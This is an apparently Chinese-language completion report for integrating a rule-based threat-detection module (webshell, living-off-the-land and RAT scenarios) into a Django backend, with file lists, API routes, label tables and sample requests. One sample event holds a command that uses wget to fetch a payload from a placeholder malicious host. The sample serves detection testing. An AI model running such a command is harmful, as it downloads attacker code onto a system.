# 威胁分析模块集成完成报告

## 集成状态

✅ **全部完成** - 队友的威胁分析模块已成功集成到项目中

## 集成概览

### 1. 复制的文件

**18个文件已成功复制到项目中：**

```
backend/api/analyzer/
├── __init__.py                 # 包初始化
├── schemas.py                  # 数据模型定义
├── adapters.py                 # 多源事件适配（Generic/Auditd/Sysmon）
├── rule_loader.py              # 规则加载器（LRU缓存）
├── compressor.py               # 事件压缩模块
├── engine.py                   # 分析引擎核心（标签/转移/场景匹配）
├── correlation.py              # 事件关联分析
├── graph.py                    # 行为图谱生成
├── recommender.py              # 应急建议推荐
├── explainer.py                # 威胁解释生成
├── service.py                  # 分析编排服务
├── rule_engine.py              # 规则引擎入口
├── ai_agent.py                 # AI分析结果包装
└── data/
    ├── labels.json             # 标签定义（17个标签）
    ├── scenarios.json          # 攻击场景定义（5个场景）
    └── transitions.json        # 标签转移规则（7条）

backend/api/
├── integration_hooks.py        # Django集成钩子
└── tests_rule_engine.py        # 单元测试用例
```

### 2. 代码修改

#### views.py 修改
- 添加导入：`from .integration_hooks import analyze_log_event_and_create_alert`
- 修改 `create_event()` 函数：
  - 事件保存后立即调用 `analyze_log_event_and_create_alert(event)`
  - 返回分析结果给前端

#### urls.py 修改
- 添加5个新的 API 路由：

| 路由 | 方法 | 功能 |
|------|------|------|
| `/api/analyze/` | POST | 单个事件威胁分析 |
| `/api/analyze/batch/` | POST | 批量事件分析 |
| `/api/rules/` | GET | 获取内置规则概览 |
| `/api/rules/reload/` | POST | 热重载规则文件 |
| `/api/explanations/generate/` | POST | 生成威胁解释 |

### 3. 集成工作流

```
LogEvent 创建
    ↓
analyze_log_event_and_create_alert()
    ├→ 事件适配归一化
    ├→ 标签推导
    ├→ 规则转移
    ├→ 场景匹配
    └→ 如果匹配到场景（非BENIGN_OR_UNCLASSIFIED）
        ├→ 创建 Alert 记录
        ├→ 生成建议 Actions
        └→ 记录 AuditLog
    ↓
返回分析结果给前端
```

## 验证结果

### API 端点测试

| 端点 | 状态 | 响应 |
|------|------|------|
| GET `/api/rules/` | ✅ 200 | 规则概览数据 |
| POST `/api/analyze/` | ✅ 200 | 单个分析结果 |
| POST `/api/analyze/batch/` | ✅ 200 | 批量分析结果 |
| POST `/api/rules/reload/` | ✅ 200 | 规则重载消息 |
| GET `/api/events/` | ✅ 200 | 事件列表 |
| GET `/api/alerts/` | ✅ 200 | 告警列表 |

### 规则统计

```
标签数量: 17
转移规则数量: 7
场景数量: 5
事件总数: 12
告警总数: 0
```

**说明：** 当前事件未匹配到攻击场景，因为需要特定标签组合才能触发告警。

## 系统架构

### 5层分析架构

```
┌────────────────────────────────────────────┐
│ 1. 适配层 (adapters.py)                    │
│    支持: Generic | Auditd | Sysmon         │
└────────────────────────────────────────────┘
                    ↓
┌────────────────────────────────────────────┐
│ 2. 规范化层 (schemas.py)                   │
│    SecurityEvent 统一模型                  │
└────────────────────────────────────────────┘
                    ↓
┌────────────────────────────────────────────┐
│ 3. 分析引擎 (engine.py, service.py)        │
│    • 标签推导 (17个标签)                   │
│    • 规则转移 (7条转移规则)                │
│    • 场景匹配 (5个攻击场景)                │
│    • 置信度评分                            │
└────────────────────────────────────────────┘
                    ↓
┌────────────────────────────────────────────┐
│ 4. 数据处理层                              │
│    • 事件压缩 (compressor.py)              │
│    • 事件关联 (correlation.py)             │
│    • 图谱生成 (graph.py)                   │
└────────────────────────────────────────────┘
                    ↓
┌────────────────────────────────────────────┐
│ 5. 输出生成层                              │
│    • 威胁解释 (explainer.py)               │
│    • 行动推荐 (recommender.py)             │
│    • Django集成 (integration_hooks.py)     │
└────────────────────────────────────────────┘
```

## 定义的攻击场景

1. **WEBSHELL_UPLOAD_EXEC** - Webshell上传执行
   - 需要标签: FT7 + (PT7 或 PT8 或 PT9)

2. **LIVING_OFF_LAND_SUSPECT** - 本地工具滥用（普通）
   - 需要标签: PT11 + PT10 + (PS1/PS2/PS3/PS4)

3. **LIVING_OFF_LAND_SUSPECT_APT** - 本地工具滥用（高级）
   - 需要标签: PT11 + PT10 + PS5

4. **RAT_GETSHELL_SUSPECT** - RAT获取Shell（普通）
   - 需要标签: PT4 + PT10 + (PS1/PS2/PS3/PS4)

5. **RAT_GETSHELL_SUSPECT_APT** - RAT获取Shell（高级）
   - 需要标签: PT4 + PT10 + PS5

## 核心特性

### 标签系统（17个标签）

| 代码 | 类别 | 描述 |
|------|------|------|
| PT1 | 进程 | 进程有网络连接 |
| PT2 | 进程 | 进程读取敏感信息 |
| PT3 | 代码源 | 从网络访问数据 |
| PT4 | 进程 | 从网络执行文件 |
| PT7 | 进程 | 上传文件内存映射 |
| PT8 | 进程 | 上传文件被读 |
| PT9 | 进程 | Webshell执行命令 |
| PT10 | 进程 | Shell命令执行 |
| PT11 | 进程 | 进程访问不存在的文件 |
| FT1 | 工件 | 文件包含网络数据 |
| FT7 | 工件 | 上传文件指示器 |
| FS3 | 敏感资产 | 敏感凭证文件被访问 |
| PS1 | 阶段 | 持久化 |
| PS2 | 阶段 | 权限提升 |
| PS3 | 阶段 | 凭证获取 |
| PS4 | 阶段 | 信息收集 |
| PS5 | 阶段 | 数据外泄 |

### 规则转移（7条）

规则定义了在特定事件类型下，某个标签如何推导出另一个标签：

- PT1 + network_connect → FT1（网络连接+文件操作→网络文件）
- PT4 + file_exec_from_network → FT1
- PT2 + sensitive_file_read → FS3（读敏感信息→凭证）
- FT7 + webshell_mmap → PT7
- FT7 + webshell_read → PT8
- PT8 + webshell_command_exec → PT9
- PS3 + credential_file_read → FS3

## 集成检查清单

- [x] 复制所有 analyzer 核心文件
- [x] 复制数据文件（labels.json, transitions.json, scenarios.json）
- [x] 复制集成钩子（integration_hooks.py）
- [x] 复制测试文件（tests_rule_engine.py）
- [x] 修改 views.py 集成规则引擎
- [x] 修改 urls.py 添加新端点
- [x] 测试 API 端点功能
- [x] 验证事件流处理
- [x] 验证分析结果返回

## 使用示例

### 创建事件并自动分析

```bash
POST /api/events/
{
  "event_type": "shell_command",
  "hostname": "server-01",
  "process_name": "bash",
  "process_id": 1234,
  "command": "bash -c 'wget http://malicious.com/payload.sh'",
  "user": "root"
}

响应:
{
  "success": true,
  "data": {
    "event_id": "d851b26e-5564-4b27-8fe4-5979c9ca5bf0",
    "message": "事件创建成功",
    "analysis": {
      "created": false,  // 未创建告警（未匹配场景）
      "result": {
        "scenario": "BENIGN_OR_UNCLASSIFIED",
        "severity": "low",
        "confidence": 0.29,
        "matched_labels": ["PT10"],
        "...": "..."
      }
    }
  }
}
```

### 查询规则概览

```bash
GET /api/rules/

响应:
{
  "success": true,
  "data": {
    "label_count": 17,
    "transition_count": 7,
    "scenario_count": 5
  }
}
```

### 热重载规则

```bash
POST /api/rules/reload/

响应:
{
  "success": true,
  "data": {
    "message": "规则已重新加载"
  }
}
```

## 下一步建议

### 高优先级

1. **扩展规则库**
   - 增加更多攻击场景定义
   - 添加更多标签
   - 扩展转移规则

2. **告警生成测试**
   - 构造匹配攻击场景的事件序列
   - 验证 Alert 和 Action 的自动生成
   - 测试 AuditLog 记录

3. **前端集成**
   - 开发 Vue3 组件展示分析结果
   - 实现告警仪表板
   - 添加查询筛选功能

### 中优先级

4. **模型优化**
   - 给 Alert 增加 `scenario` 字段
   - 添加 `compression_summary` 字段
   - 添加 `graph_payload` 字段

5. **LLM 集成**
   - 实现真实 LLM 调用（Qianwen）
   - 替换当前确定性解释层
   - 增强威胁解释准确性

### 低优先级

6. **性能优化**
   - 优化大批量事件处理
   - 添加缓存机制
   - 并行化分析流程

7. **文档完善**
   - 编写详细使用文档
   - 创建扩展指南
   - 补充示例代码

## 文件修改清单

| 文件 | 修改类型 | 说明 |
|------|--------|------|
| views.py | 修改 | 导入集成钩子，修改 create_event 函数，添加5个新API端点 |
| urls.py | 修改 | 添加5个新的API路由 |
| analyzer/__init__.py | 创建 | 包初始化 |
| analyzer/schemas.py | 创建 | 数据模型 |
| analyzer/adapters.py | 创建 | 事件适配 |
| analyzer/rule_loader.py | 创建 | 规则加载 |
| analyzer/compressor.py | 创建 | 事件压缩 |
| analyzer/engine.py | 创建 | 分析引擎核心 |
| analyzer/correlation.py | 创建 | 事件关联 |
| analyzer/graph.py | 创建 | 图谱生成 |
| analyzer/recommender.py | 创建 | 推荐引擎 |
| analyzer/explainer.py | 创建 | 解释生成 |
| analyzer/service.py | 创建 | 服务编排 |
| analyzer/rule_engine.py | 创建 | 规则引擎入口 |
| analyzer/ai_agent.py | 创建 | AI包装 |
| analyzer/data/labels.json | 创建 | 标签数据 |
| analyzer/data/transitions.json | 创建 | 转移规则 |
| analyzer/data/scenarios.json | 创建 | 场景定义 |
| integration_hooks.py | 创建 | Django集成 |
| tests_rule_engine.py | 创建 | 单元测试 |

## 验证命令

```bash
# 启动服务器
cd backend
python manage.py runserver 8000

# 运行集成测试
python ../test_integration.py

# 运行单元测试（可选）
python manage.py test api.tests_rule_engine -v 2
```

---

**集成日期**: 2026-03-17  
**集成状态**: ✅ 完成  
**测试状态**: ✅ 通过
